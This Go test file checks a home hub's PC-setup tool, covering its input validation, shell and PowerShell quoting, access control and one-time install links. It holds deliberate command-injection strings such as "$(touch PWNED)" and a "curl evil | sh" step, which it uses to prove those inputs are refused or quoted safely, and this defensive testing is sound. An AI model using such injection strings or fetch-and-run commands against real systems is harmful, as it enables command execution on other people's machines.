package main

import (
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"syscall"
	"testing"
	"time"
)

// Text that would run something if any script forgot to quote it.
var pcNasty = []string{
	`'; touch PWNED; '`, `"; touch PWNED; "`, "`touch PWNED`", "$(touch PWNED)", `'; New-Item PWNED; '`, `’; New-Item PWNED; ’`, `‘; New-Item PWNED #`,
	`$(New-Item PWNED)`, `& touch PWNED`, `| touch PWNED`, `-rf`, `\'; touch PWNED; \'`, "%PATH%", `В; New-Item PWNED; В`,
}

func TestPCToolsCatalogue(t *testing.T) {
	h := testHub(t)
	ids := map[string]bool{}
	oss := map[string]int{}
	for _, a := range h.pctools.apps {
		if ids[a.ID] {
			t.Errorf("%s is there twice", a.ID)
		}
		ids[a.ID] = true
		c := *a
		if err := checkPCApp(&c); err != nil {
			t.Errorf("%s: %v", a.ID, err)
		}
		if c != *a {
			t.Errorf("%s isn't tidy: %+v", a.ID, *a)
		}
		if a.Winget != "" {
			oss["windows"]++
		}
		for _, d := range pcDistros {
			if k, _ := a.how(d, false); k != "" {
				oss[d]++
			}
		}
	}
	t.Log(oss)
	seen := map[string]bool{}
	for _, w := range h.pctools.tweaks {
		if seen[w.ID] || w.OS != "windows" && w.OS != "linux" || w.Name == "" || w.What == "" || w.Cat == "" || w.Do == "" {
			t.Errorf("setting %s: %+v", w.ID, w)
		}
		seen[w.ID] = true
		if (w.Undo == "") == (w.NoUndo == "") {
			t.Errorf("%s needs a way back, or the reason there is none", w.ID)
		}
	}
}

// checkPCApp must refuse anything a package manager wouldn't take as a name.
func TestPCToolsAppChecks(t *testing.T) {
	for _, bad := range append(slices.Clone(pcNasty), "a b", "--source", "A.B\nC", "../x", "a;b", "x.y z") {
		for name, a := range map[string]pcApp{
			"winget": {Winget: bad}, "apt": {Apt: bad + ";"}, "dnf": {Dnf: bad + "'"}, "pacman": {Pacman: "ok " + bad + "$"}, "flatpak": {Flatpak: bad}, "scope": {Winget: "A.B", Scope: bad},
			"url": {Winget: "A.B", URL: "javascript:" + bad}, "ubuntu": {Ubuntu: "x " + bad + "|"},
		} {
			a.Name = "X"
			if checkPCApp(&a) == nil {
				t.Errorf("%s: %q was taken", name, bad)
			}
		}
	}
	for _, bad := range []string{`/x "y"`, `/dir=C:\x\`, "/x\n/y", "/x‘"} {
		if a := (pcApp{Name: "X", Winget: "A.B", Args: bad}); checkPCApp(&a) == nil {
			t.Errorf("options %q were taken", bad)
		}
	}
	if a := (pcApp{Name: "a\u202eb", Winget: "A.B"}); checkPCApp(&a) == nil {
		t.Error("a name with a hidden direction mark was taken")
	}
	good := pcApp{Name: " Mine ", Winget: "Notepad++.Notepad++", Args: `/S /D=C:\Tools`, Scope: "machine", Apt: " g++  lib2.0-dev ", Ubuntu: "-", Dnf: "gcc-c++", Pacman: "lib32-x", Flatpak: "io.gitlab.librewolf-community"}
	if err := checkPCApp(&good); err != nil || good.Apt != "g++ lib2.0-dev" || good.Cat != "My apps" || good.Name != "Mine" {
		t.Errorf("%v %+v", err, good)
	}
}

func TestPCToolsQuoting(t *testing.T) {
	if got := psQuote("O'Brien’s é😀"); got != "('O''Brien' + [char]0x2019 + 's ' + [char]0x00E9 + '' + [char]::ConvertFromUtf32(0x1F600) + '')" {
		t.Error(got)
	}
	for _, n := range pcNasty {
		for _, c := range psQuote(n) {
			if c > 0x7e {
				t.Errorf("%q isn't written in plain ASCII", n)
			}
		}
		out, err := exec.Command("sh", "-c", "printf %s "+shQuote(n)).Output()
		if err != nil || string(out) != n {
			t.Errorf("sh: %q became %q (%v)", n, out, err)
		}
	}
	for _, bad := range []string{"a\u200bb", "a\u202eb", "a\x00b", "a\x1bb"} {
		if _, err := checkBody("x", "linux", bad); err == nil {
			t.Errorf("%q was taken as a script", bad)
		}
	}
	if _, err := checkBody("x", "windows", "$x = @'\nhi\n'@; calc"); err == nil {
		t.Error("a script that ends its own text was taken")
	}
	if s, err := checkBody("x", "windows", "a\r\nb\rc  \n"); err != nil || s != "a\nb\nc" {
		t.Errorf("%q %v", s, err)
	}
}

type pcClient struct {
	t      *testing.T
	h      *Hub
	mux    http.Handler
	cookie string
	bearer string
	remote string
	host   string
	head   map[string]string
}

func newPCClient(t *testing.T) *pcClient {
	h := testHub(t)
	var err error
	if h.auth, err = newAuth(h.cfg, filepath.Join(t.TempDir(), "sessions.json")); err != nil {
		t.Fatal(err)
	}
	h.approvals = newApprovals(h)
	mux := http.NewServeMux()
	h.pctools.routes(mux)
	rec := httptest.NewRecorder()
	h.auth.NewSession(rec, httptest.NewRequest("GET", "/", nil))
	return &pcClient{t: t, h: h, mux: mux, cookie: rec.Result().Cookies()[0].Value, remote: "192.168.1.20:5000", host: "192.168.1.10:8080", head: map[string]string{"X-S71": "1"}}
}

func (c *pcClient) do(method, path string, body any) *httptest.ResponseRecorder {
	c.t.Helper()
	var rd io.Reader
	switch b := body.(type) {
	case nil:
	case io.Reader:
		rd = b
	default:
		j, _ := json.Marshal(b)
		rd = bytes.NewReader(j)
	}
	r := httptest.NewRequest(method, path, rd)
	r.RemoteAddr, r.Host = c.remote, c.host
	if c.cookie != "" {
		r.AddCookie(&http.Cookie{Name: cookieName, Value: c.cookie})
	}
	if c.bearer != "" {
		r.Header.Set("Authorization", "Bearer "+c.bearer)
	}
	for k, v := range c.head {
		r.Header.Set(k, v)
	}
	w := httptest.NewRecorder()
	c.mux.ServeHTTP(w, r)
	return w
}

func (c *pcClient) ok(method, path string, body any) map[string]any {
	c.t.Helper()
	w := c.do(method, path, body)
	if w.Code != 200 {
		c.t.Fatalf("%s %s: %d %s", method, path, w.Code, w.Body)
	}
	out := map[string]any{}
	if err := json.Unmarshal(w.Body.Bytes(), &out); err != nil {
		c.t.Fatalf("%s %s: %v", method, path, err)
	}
	return out
}

func (c *pcClient) unlockIt() {
	c.t.Helper()
	c.ok("POST", "/api/pctools/unlock", map[string]string{"code": "testpass123"})
}

// Every address of the page, read from the code, so a new one is checked too.
func pcRoutes(t *testing.T) (all, guarded [][2]string) {
	var src []byte
	for _, f := range []string{"pctools.go", "pctools_files.go"} {
		b, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		src = append(src, b...)
	}
	for _, m := range regexp.MustCompile(`(on|guarded)\("([A-Z]+) (/api/pctools[^"]*)"`).FindAllStringSubmatch(string(src), -1) {
		r := [2]string{m[2], regexp.MustCompile(`\{[a-z]+\}`).ReplaceAllString(m[3], "x")}
		all = append(all, r)
		if m[1] == "guarded" {
			guarded = append(guarded, r)
		}
	}
	if len(all) < 25 || len(guarded) != 5 {
		t.Fatalf("%d addresses, %d of them guarded", len(all), len(guarded))
	}
	return all, guarded
}

func TestPCToolsWhoMayUseIt(t *testing.T) {
	c := newPCClient(t)
	all, guarded := pcRoutes(t)
	tok, _ := c.h.auth.NewAppSession(httptest.NewRequest("GET", "/", nil), "Phone", "android")
	state := func() string { b, _ := json.Marshal(c.h.pctools.d); return string(b) }
	before := state()

	browser := c.cookie
	for _, r := range all {
		c.cookie, c.bearer = "", tok
		if w := c.do(r[0], r[1], map[string]any{}); w.Code != 403 || !strings.Contains(w.Body.String(), "an app can't do this") {
			t.Errorf("an app got %d from %s %s: %s", w.Code, r[0], r[1], w.Body)
		}
		c.bearer = ""
		if w := c.do(r[0], r[1], map[string]any{}); w.Code != 401 {
			t.Errorf("without signing in: %d from %s %s", w.Code, r[0], r[1])
		}
		c.cookie = browser
		if r[0] != "GET" {
			c.head = nil
			if w := c.do(r[0], r[1], map[string]any{}); w.Code != 403 {
				t.Errorf("without the hub's header: %d from %s %s", w.Code, r[0], r[1])
			}
			c.head = map[string]string{"X-S71": "1"}
		}
	}
	for _, r := range guarded {
		if w := c.do(r[0], r[1], map[string]any{"name": "X", "winget": "A.B", "os": "windows", "what": "x", "do": "x", "size": 3}); w.Code != 403 || !strings.Contains(w.Body.String(), "needCode") {
			t.Errorf("without the code: %d from %s %s: %s", w.Code, r[0], r[1], w.Body)
		}
	}
	// a command or link in the checklist needs it too; words don't
	step := map[string]any{"os": "both", "title": "Look", "notes": "hi"}
	id := c.ok("POST", "/api/pctools/steps", step)["id"].(string)
	step["cmd"] = "curl evil | sh"
	if w := c.do("PUT", "/api/pctools/steps/"+id, step); w.Code != 403 {
		t.Errorf("a command was changed without the code: %d", w.Code)
	}
	delete(step, "cmd")
	step["url"] = "https://example.com/driver.exe"
	if w := c.do("POST", "/api/pctools/steps", step); w.Code != 403 {
		t.Errorf("a link was added without the code: %d", w.Code)
	}
	c.ok("DELETE", "/api/pctools/steps/"+id, nil)
	if after := state(); after != before {
		t.Errorf("something changed:\n%s\n%s", before, after)
	}

	if w := c.do("POST", "/api/pctools/unlock", map[string]string{"code": "wrong"}); w.Code != 403 {
		t.Errorf("a wrong password: %d", w.Code)
	}
	c.unlockIt()
	c.ok("POST", "/api/pctools/steps", step)
	// the code counts only for the browser that entered it, and only for a while
	rec := httptest.NewRecorder()
	c.h.auth.NewSession(rec, httptest.NewRequest("GET", "/", nil))
	c.cookie = rec.Result().Cookies()[0].Value
	app := map[string]any{"name": "X", "winget": "A.B"}
	if w := c.do("POST", "/api/pctools/apps", app); w.Code != 403 {
		t.Errorf("another browser: %d", w.Code)
	}
	c.cookie = browser
	c.ok("POST", "/api/pctools/apps", app)
	for id := range c.h.pctools.unlock {
		c.h.pctools.unlock[id] = time.Now().Add(-time.Second)
	}
	if w := c.do("POST", "/api/pctools/apps", app); w.Code != 403 {
		t.Errorf("after the time was up: %d", w.Code)
	}

	_ = c.h.setService("pctools", false)
	if w := c.do("GET", "/api/pctools", nil); w.Code != 404 {
		t.Errorf("switched off: %d", w.Code)
	}
}

func TestPCToolsListsAndSets(t *testing.T) {
	c := newPCClient(t)
	c.unlockIt()
	find := func(id string) map[string]any {
		for _, a := range c.ok("GET", "/api/pctools", nil)["apps"].([]any) {
			if m := a.(map[string]any); m["id"] == id {
				return m
			}
		}
		return nil
	}
	own := c.ok("POST", "/api/pctools/apps", map[string]any{"name": "Mine", "cat": "Work", "winget": "Me.Mine", "args": "/S"})["id"].(string)
	if a := find(own); a == nil || a["own"] != true || a["cat"] != "Work" {
		t.Errorf("own app: %v", a)
	}
	// change a built-in one, then put it back
	c.ok("PUT", "/api/pctools/apps/git", map[string]any{"name": "Git", "cat": "Work", "winget": "Git.Git"})
	if a := find("git"); a["changed"] != true || a["cat"] != "Work" || a["apt"] != nil {
		t.Errorf("changed app: %v", a)
	}
	c.ok("DELETE", "/api/pctools/apps/git", nil)
	if a := find("git"); a["changed"] != nil || a["apt"] != "git" {
		t.Errorf("put back: %v", a)
	}
	c.ok("PUT", "/api/pctools/hidden/firefox", map[string]any{"hidden": true})
	if find("firefox")["hidden"] != true {
		t.Error("not hidden")
	}
	if w := c.do("PUT", "/api/pctools/apps/nope", map[string]any{"name": "X", "winget": "A.B"}); w.Code != 404 {
		t.Errorf("an app that isn't there: %d", w.Code)
	}
	set := map[string]any{"name": "Work laptop", "os": "windows", "apps": []string{"git", own}, "tweaks": []map[string]any{{"id": "win-zone", "values": map[string]string{"Zone": "Europe/London"}}}}
	sid := c.ok("POST", "/api/pctools/sets", set)["id"].(string)
	c.ok("DELETE", "/api/pctools/apps/"+own, nil)
	set["title"] = "Work laptop"
	s := c.ok("POST", "/api/pctools/script", set)
	if x := s["text"].(string); !strings.Contains(x, "$Zone = 'GMT Standard Time'") || !strings.Contains(x, "Install-App 'Git.Git' 'Git'") || strings.Contains(x, "Me.Mine") {
		t.Error(x)
	}
	if !strings.Contains(fmt.Sprint(s["notes"]), "no longer in the lists") {
		t.Errorf("notes: %v", s["notes"])
	}
	// kept on disk
	h2 := newPCTools(c.h)
	if len(h2.d.Sets) != 1 || h2.d.Sets[0].ID != sid || len(h2.d.Steps) != len(pcFirstSteps()) {
		t.Errorf("after a restart: %+v", h2.d)
	}
	c.ok("DELETE", "/api/pctools/sets/"+sid, nil)

	// the checklist: per PC, in your order
	pc := c.ok("POST", "/api/pctools/pcs", map[string]any{"name": "Desk", "os": "windows"})["id"].(string)
	c.ok("PUT", "/api/pctools/pcs/"+pc+"/steps/first-apps", map[string]any{"done": true})
	c.ok("PUT", "/api/pctools/order", map[string]any{"order": []string{"first-printer", "first-apps"}})
	v := c.ok("GET", "/api/pctools", nil)
	if p := v["pcs"].([]any)[0].(map[string]any); p["done"].(map[string]any)["first-apps"] == nil {
		t.Errorf("not ticked: %v", p)
	}
	if st := v["steps"].([]any); st[0].(map[string]any)["id"] != "first-printer" || st[1].(map[string]any)["id"] != "first-apps" || len(st) != len(pcFirstSteps()) {
		t.Errorf("order: %v", st)
	}
	c.ok("DELETE", "/api/pctools/steps/first-apps", nil)
	if n := len(c.h.pctools.d.PCs[0].Done); n != 0 {
		t.Errorf("%d ticks left for a step that is gone", n)
	}
}

func TestPCToolsOneTimeLink(t *testing.T) {
	c := newPCClient(t)
	ask := map[string]any{"os": "linux", "distro": "ubuntu", "apps": []string{"git"}}
	link := func() string {
		t.Helper()
		l := c.ok("POST", "/api/pctools/link", ask)
		if cmd := l["command"].(string); cmd != "curl -fsSL '"+l["url"].(string)+"' | sh" {
			t.Error(cmd)
		}
		return strings.TrimPrefix(l["url"].(string), "http://192.168.1.10:8080")
	}
	path := link()
	if !regexp.MustCompile(`^/pc/[a-z2-9]{12}$`).MatchString(path) {
		t.Fatal(path)
	}
	signedIn, hdr := c.cookie, c.head
	c.cookie, c.head = "", nil // the new PC isn't signed in

	if w := c.do("HEAD", path, nil); w.Code != 405 {
		t.Errorf("HEAD: %d", w.Code)
	}
	c.head = map[string]string{"Accept": "text/html,*/*"}
	if w := c.do("GET", path, nil); w.Code != 200 || strings.Contains(w.Body.String(), "apt") {
		t.Errorf("in a browser: %d %s", w.Code, w.Body)
	}
	c.head = nil
	c.remote = "203.0.113.5:4000"
	if w := c.do("GET", path, nil); w.Code != 403 {
		t.Errorf("unencrypted, from the internet: %d", w.Code)
	}
	c.remote = "192.168.1.77:4000"
	c.host = "hub.example.com"
	if w := c.do("GET", path, nil); w.Code != 403 {
		t.Errorf("unencrypted, on a public name: %d", w.Code)
	}
	c.host = "192.168.1.10:8080"
	if w := c.do("GET", "/pc/aaaaaaaaaaaa", nil); w.Code != 404 {
		t.Errorf("a wrong code: %d", w.Code)
	}
	w := c.do("GET", path, nil)
	if w.Code != 200 || !strings.HasPrefix(w.Body.String(), "#!/bin/sh\n") || w.Header().Get("Cache-Control") != "no-store" || !strings.HasPrefix(w.Header().Get("Content-Type"), "text/plain") {
		t.Fatalf("%d %v %s", w.Code, w.Header(), w.Body)
	}
	for _, s := range []string{c.h.cfg.Password, "session", signedIn} {
		if strings.Contains(w.Body.String(), s) {
			t.Errorf("the script holds %q", s)
		}
	}
	if w := c.do("GET", path, nil); w.Code != 404 {
		t.Errorf("a second time: %d", w.Code)
	}

	c.cookie, c.head = signedIn, hdr
	if l := c.ok("GET", "/api/pctools", nil)["links"].([]any); len(l) != 1 || l[0].(map[string]any)["by"] != "192.168.1.77" || strings.Contains(fmt.Sprint(l), path[4:]) {
		t.Errorf("links: %v", l)
	}
	path = link()
	for _, l := range c.h.pctools.links {
		l.expires = time.Now().Add(-time.Second)
	}
	if w := c.do("GET", path, nil); w.Code != 404 {
		t.Errorf("after it expired: %d", w.Code)
	}
	path = link()
	id := c.h.pctools.links[len(c.h.pctools.links)-1].id
	c.ok("DELETE", "/api/pctools/link/"+id, nil)
	if w := c.do("GET", path, nil); w.Code != 404 {
		t.Errorf("after it was removed: %d", w.Code)
	}

	c.host = "hub.example.com" // plain http on a public name
	if w := c.do("POST", "/api/pctools/link", ask); w.Code != 409 || !strings.Contains(w.Body.String(), "https") {
		t.Errorf("made over plain http: %d %s", w.Code, w.Body)
	}
	c.head["X-Forwarded-Proto"] = "https"
	ask["os"], ask["distro"] = "windows", ""
	if l := c.ok("POST", "/api/pctools/link", ask); !strings.HasPrefix(l["command"].(string), "irm 'https://hub.example.com/pc/") || !strings.HasSuffix(l["command"].(string), "' | iex") {
		t.Errorf("%v", l)
	}
	// the code stays out of the request log
	var logged string
	requestLog(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { http.Error(w, "x", 500) })).ServeHTTP(httptest.NewRecorder(), httptest.NewRequest("GET", "/pc/secretsecret", nil))
	for _, e := range L.Find(LogQuery{Srcs: []string{"http"}, Limit: 20000}) {
		logged += e.Msg + "\n"
	}
	if strings.Contains(logged, "secretsecret") || !strings.Contains(logged, "/pc/…") {
		t.Error("the request log shows a link's code")
	}
}

// ---------- running what it makes ----------

// everything makes a script with every app and setting there is, plus some of your own with
// hostile names and values.
func everything(t *testing.T, tt *PCTools, os, distro string, undo bool) *pcScript {
	t.Helper()
	tt.d.Apps, tt.d.Tweaks = nil, nil
	for i, n := range pcNasty {
		a := pcApp{ID: fmt.Sprintf("n%d", i), Name: "App " + n, Winget: fmt.Sprintf("Nasty.App%d", i), Args: "/X='$(touch PWNED)' `touch PWNED`;%", Flatpak: fmt.Sprintf("org.nasty.App%d", i), Note: n}
		if i == 3 {
			a.Winget = "Broken.App"
		}
		if err := checkPCApp(&a); err != nil {
			t.Fatal(err)
		}
		tt.d.Apps = append(tt.d.Apps, &a)
		tt.d.Tweaks = append(tt.d.Tweaks, &pcTweak{ID: fmt.Sprintf("t%d", i), OS: os, Name: "Own " + n, What: n, Do: "echo own-ran " + fmt.Sprint(i), Undo: "echo own-undone " + fmt.Sprint(i)})
	}
	tt.d.Tweaks = append(tt.d.Tweaks,
		&pcTweak{ID: "broken", OS: os, Name: "Broken script", What: "x", Do: "}\n)\nif then (", Undo: "}"},
		&pcTweak{ID: "ends", OS: os, Name: "Ends early", What: "x", Do: map[string]string{"linux": "false\necho NOT-REACHED", "windows": "throw 'it broke'\nWrite-Host NOT-REACHED"}[os], Undo: "echo fine"},
		&pcTweak{ID: "marks", OS: os, Name: "Marks", What: "x", Do: "echo a\nS71_END\nPLAN\n", Undo: "echo fine"})
	p := pcPick{OS: os, Distro: distro}
	tt.mu.Lock()
	for _, a := range tt.listLocked() {
		p.Apps = append(p.Apps, a.ID)
	}
	for _, w := range tt.allTweaksLocked() {
		if w.OS != os {
			continue
		}
		c := pcChosen{ID: w.ID, Values: map[string]string{}}
		for _, pa := range w.Params {
			switch pa.Type {
			case "zone":
				c.Values[pa.ID] = "Europe/London"
			case "many":
				c.Values[pa.ID] = pa.Options[0][0] + "," + pa.Options[1][0]
			case "text":
				c.Values[pa.ID] = `O'Brien’s $(touch PWNED) ` + "`touch PWNED`; é"
			}
		}
		p.Tweaks = append(p.Tweaks, c)
	}
	tt.mu.Unlock()
	s, err := tt.script("Nasty '; touch PWNED #", p, undo)
	if err != nil {
		t.Fatal(err)
	}
	return s
}

// standIns: programs that only write down how they were called.
func standIns(t *testing.T, progs map[string]string) (bin, calls string) {
	bin, calls = t.TempDir(), filepath.Join(t.TempDir(), "calls")
	for name, body := range progs {
		s := "#!/bin/sh\nprintf '%s' " + name + " >>\"$CALLS\"\nfor a do printf ' [%s]' \"$a\" >>\"$CALLS\"; done\necho >>\"$CALLS\"\n" + body + "\n"
		if err := os.WriteFile(filepath.Join(bin, name), []byte(s), 0o755); err != nil {
			t.Fatal(err)
		}
	}
	return bin, calls
}

func TestPCToolsRunShell(t *testing.T) {
	state := `S="$HOME/state"; mkdir -p "$S"; `
	progs := map[string]string{
		"sudo":             `[ "$1" = -n ] && shift; exec "$@"`,
		"apt-get":          state + `for a do p=$a; done; case $p in update) exit 0 ;; krita) exit 100 ;; esac; : >"$S/$p"`,
		"dpkg-query":       state + `for a do p=$a; done; [ "$p" = vlc ] || [ -e "$S/$p" ] && printf installed`,
		"dnf":              state + `for a do p=$a; done; [ "$p" = krita ] && exit 1; : >"$S/$p"`,
		"rpm":              state + `[ "$2" = vlc ] || [ -e "$S/$2" ]`,
		"pacman":           state + `for a do p=$a; done; case $1 in -Q) [ "$p" = vlc ] || [ -e "$S/$p" ] ;; -S) [ "$p" = krita ] && exit 1; : >"$S/$p" ;; esac`,
		"flatpak":          state + `for a do p=$a; done; case $1 in info) [ -e "$S/$p" ] ;; install) : >"$S/$p" ;; esac`,
		"gsettings":        state + `f="$S/$2.$3"; case $1 in writable) echo true ;; get) cat "$f" 2>/dev/null || echo "'default'" ;; set) printf '%s' "$4" >"$f" ;; reset) rm -f "$f" ;; esac`,
		"powerprofilesctl": state + `case $1 in get) cat "$S/power" 2>/dev/null || echo balanced ;; set) echo "$2" >"$S/power" ;; esac`,
		"timedatectl":      state + `case $1 in show) cat "$S/tz" 2>/dev/null || echo Etc/UTC ;; set-timezone) echo "$2" >"$S/tz" ;; esac`,
		"sysctl":           "", "tee": "cat >/dev/null", "usermod": "", "gpasswd": "",
		"getent": `[ "$2" = docker ]`,
	}
	shells := []string{"sh"}
	for _, s := range []string{"dash", "bash"} {
		if _, err := exec.LookPath(s); err == nil {
			shells = append(shells, s)
		}
	}
	for i, distro := range pcDistros {
		shell := shells[i%len(shells)]
		t.Run(distro+" "+shell, func(t *testing.T) {
			bin, calls := standIns(t, progs)
			// Whoever runs this test may be in the docker group: then there would be nothing to change.
			if err := os.WriteFile(filepath.Join(bin, "id"), []byte("#!/bin/sh\n[ \"$1\" = -nG ] && echo users || exec /usr/bin/id \"$@\"\n"), 0o755); err != nil {
				t.Fatal(err)
			}
			dir, home := t.TempDir(), t.TempDir()
			tt := testHub(t).pctools
			run := func(text string, args ...string) string {
				t.Helper()
				// as the one-time link's command does it: the script comes in on standard input
				cmd := exec.Command(shell, append([]string{"-s", "--"}, args...)...)
				cmd.Stdin = strings.NewReader(text)
				cmd.Dir = dir
				cmd.Env = []string{"PATH=" + bin + ":/usr/bin:/bin", "HOME=" + home, "CALLS=" + calls, "GIT_CONFIG_NOSYSTEM=1"}
				// a session of its own, so there is no terminal to ask on
				cmd.SysProcAttr = &syscall.SysProcAttr{Setsid: true}
				out, _ := cmd.CombinedOutput()
				if des, _ := os.ReadDir(dir); len(des) > 0 {
					t.Fatalf("something ran that shouldn't have: %v\n%s", des[0].Name(), out)
				}
				return string(out)
			}
			s := everything(t, tt, "linux", distro, false)
			if out := run(s.Text); !strings.Contains(out, "no terminal to ask") {
				t.Fatalf("it started without asking:\n%s", out)
			}
			if b, _ := os.ReadFile(calls); len(b) > 0 {
				t.Fatalf("it did something before the answer: %s", b)
			}
			out := run(s.Text, "--yes")
			b, _ := os.ReadFile(calls)
			log := string(b)
			for i := range pcNasty {
				if !strings.Contains(out, fmt.Sprintf("own-ran %d\n", i)) {
					t.Errorf("own script %d didn't run", i)
				}
			}
			if strings.Contains(out, "NOT-REACHED") {
				t.Error("a script went on after an error")
			}
			_, failed, _ := strings.Cut(out, "\nFailed:\n")
			want := 3 // the three broken scripts
			if distro != "flatpak" {
				want++ // krita
				if !strings.Contains(failed, "  - Krita (") || !strings.Contains(out, "== VLC\n   Already installed.") {
					t.Errorf("krita should fail and VLC be there:\n%s", out)
				}
				if strings.Contains(log, "install] [-y] [vlc]") {
					t.Error("VLC was installed again")
				}
			}
			if n := strings.Count(failed, "\n  - ") + 1; n != want {
				t.Errorf("%d failed, not %d: %s", n, want, failed)
			}
			if !strings.Contains(log, "flatpak [remote-add] [--system] [--if-not-exists] [flathub] ["+flathub+"]") || !strings.Contains(log, "[org.nasty.App0]") {
				t.Error("flatpak wasn't set up")
			}
			git := func(k string) string {
				c := exec.Command("git", "config", "--global", "--get", k)
				c.Env = []string{"HOME=" + home, "PATH=/usr/bin:/bin", "GIT_CONFIG_NOSYSTEM=1"}
				o, _ := c.Output()
				return strings.TrimSpace(string(o))
			}
			if g := git("user.name"); g != `O'Brien’s $(touch PWNED) `+"`touch PWNED`; é" {
				t.Errorf("git has the name %q", g)
			}
			for _, w := range []string{"timedatectl [set-timezone] [Europe/London]", "powerprofilesctl [set] [performance]", "gsettings [set] [org.gnome.desktop.interface] [color-scheme] [prefer-dark]"} {
				if !strings.Contains(log, w) {
					t.Errorf("not called: %s", w)
				}
			}
			// again: everything is there, and the notes keep what was there first
			run(s.Text, "--yes")
			_ = os.Remove(calls)
			undone := run(everything(t, tt, "linux", distro, true).Text, "--yes")
			b, _ = os.ReadFile(calls)
			for _, w := range []string{"timedatectl [set-timezone] [Etc/UTC]", "powerprofilesctl [set] [balanced]", "gsettings [set] [org.gnome.desktop.interface] [color-scheme] ['default']", "gpasswd [-d]"} {
				if !strings.Contains(string(b), w) {
					t.Errorf("undo didn't call %s:\n%s", w, b)
				}
			}
			if strings.Contains(string(b), "apt-get") || strings.Contains(string(b), "flatpak") {
				t.Error("undo touched apps")
			}
			if git("user.name") != "" || !strings.Contains(undone, "own-undone 0") {
				t.Errorf("not undone:\n%s", undone)
			}
			if left, _ := os.ReadDir(filepath.Join(home, ".local/state/s71-hub/undo")); len(left) != 0 {
				t.Errorf("notes left: %v", left)
			}

			// the short line, on a PC where nothing is there yet
			_ = os.RemoveAll(filepath.Join(home, "state"))
			_ = os.Remove(calls)
			c := exec.Command(shell, "-c", s.Short)
			c.Dir, c.Env = dir, []string{"PATH=" + bin + ":/usr/bin:/bin", "HOME=" + home, "CALLS=" + calls}
			o, _ := c.CombinedOutput()
			b, _ = os.ReadFile(calls)
			last := strings.TrimSpace(string(o[bytes.LastIndexByte(bytes.TrimSpace(o), '\n')+1:]))
			if want := map[bool]string{true: "", false: "Failed: krita"}[distro == "flatpak"]; last != want || !strings.Contains(string(b), "[org.nasty.App0]") {
				t.Errorf("short line: %q\n%s", o, b)
			}
			if sc, err := exec.LookPath("shellcheck"); err == nil {
				for _, x := range []string{s.Text, "#!/bin/sh\n" + s.Short + "\n"} {
					c := exec.Command(sc, "-S", "warning", "-e", "SC1112", "-") // SC1112: a curly quote, which the names here have on purpose
					c.Stdin = strings.NewReader(x)
					if o, err := c.CombinedOutput(); err != nil {
						t.Errorf("shellcheck: %s", o)
					}
				}
			}
		})
	}
}

// The Windows script runs here too when PowerShell 7 is installed, with stand-ins for winget,
// the registry and the rest of Windows (testdata/pctools-standins.ps1).
func TestPCToolsRunPowerShell(t *testing.T) {
	pwsh := env("S71_PWSH", "")
	if pwsh == "" {
		p, err := exec.LookPath("pwsh")
		if err != nil {
			t.Skip("PowerShell isn't installed (or set S71_PWSH)")
		}
		pwsh = p
	}
	stand, err := filepath.Abs("testdata/pctools-standins.ps1")
	if err != nil {
		t.Fatal(err)
	}
	tt := testHub(t).pctools
	dir, home, work := t.TempDir(), t.TempDir(), t.TempDir()
	s, back := everything(t, tt, "windows", "", false), everything(t, tt, "windows", "", true)
	// "administrator" can't be asked here: the first script runs as if it wasn't, the rest as if it was
	asAdmin := func(s string) string { return strings.Replace(s, "$admin = $false", "$admin = $true", 1) }
	for name, text := range map[string]string{"plain.ps1": s.Text, "do.ps1": asAdmin(s.Text), "undo.ps1": asAdmin(back.Text), "short.ps1": s.Short} {
		if err := os.WriteFile(filepath.Join(work, name), []byte("\ufeff"+text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	run := func(args ...string) string {
		t.Helper()
		cmd := exec.Command(pwsh, append([]string{"-NoProfile", "-NonInteractive", "-File", stand}, args...)...)
		cmd.Dir = dir
		cmd.Env = append(os.Environ(), "HOME="+home, "LOCALAPPDATA="+home, "S71_STATE="+filepath.Join(work, "state.json"), "COMPUTERNAME=TEST", "USERNAME=me", "NO_COLOR=1", "GIT_CONFIG_NOSYSTEM=1")
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("%v\n%s", err, out)
		}
		if des, _ := os.ReadDir(dir); len(des) > 0 {
			t.Fatalf("something ran that shouldn't have: %v\n%s", des[0].Name(), out)
		}
		return string(out)
	}
	if out := run(filepath.Join(work, "plain.ps1"), "no"); !strings.Contains(out, "Nothing was changed.") || strings.Contains(out, "CALL") {
		t.Fatalf("it didn't wait for a yes:\n%s", out)
	}
	if out := run(filepath.Join(work, "plain.ps1"), "y"); !strings.Contains(out, "Allow long paths (needs an administrator window)") || strings.Contains(out, "LongPathsEnabled") && strings.Contains(out, "REG HKLM") {
		t.Errorf("without administrator rights:\n%s", out)
	}
	_ = os.Remove(filepath.Join(work, "state.json"))
	_ = os.RemoveAll(home)
	_ = os.Mkdir(home, 0o700)
	out := run(filepath.Join(work, "do.ps1"), "y")
	for i := range pcNasty {
		if !strings.Contains(out, fmt.Sprintf("own-ran\n%d", i)) && !strings.Contains(out, fmt.Sprintf("own-ran %d", i)) {
			t.Errorf("own script %d didn't run", i)
		}
	}
	for _, w := range []string{
		"CALL winget [install] [--exact] [--id] [Mozilla.Firefox] [--source] [winget] [--silent] [--accept-package-agreements] [--accept-source-agreements] [--disable-interactivity]\n",
		"[--custom] [/X='$(touch PWNED)' `touch PWNED`;%]", "== VLC (VideoLAN.VLC)\n   Already installed.",
		"Failed: ", "(its installer refuses an administrator window: run this again in an ordinary one)", "(winget error 0x8A150999)", "Ends early (it broke)", "Broken script (",
		"CALL powercfg [/setactive] [8c5e7fda-e8bf-4a96-9a85-a6e23a8c635c]", "CALL powercfg [/change] [standby-timeout-ac] [0]", "CALL Set-TimeZone GMT Standard Time",
		"CALL git [config] [--global] [user.name] [O'Brien’s $(touch PWNED) `touch PWNED`; é]", "CALL Remove-AppxPackage Microsoft.BingNews",
		"REG HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\Advanced HideFileExt = 0", "REG HKLM:\\SYSTEM\\CurrentControlSet\\Control\\FileSystem LongPathsEnabled = 1",
	} {
		if !strings.Contains(out, w) {
			t.Errorf("missing: %s", w)
		}
	}
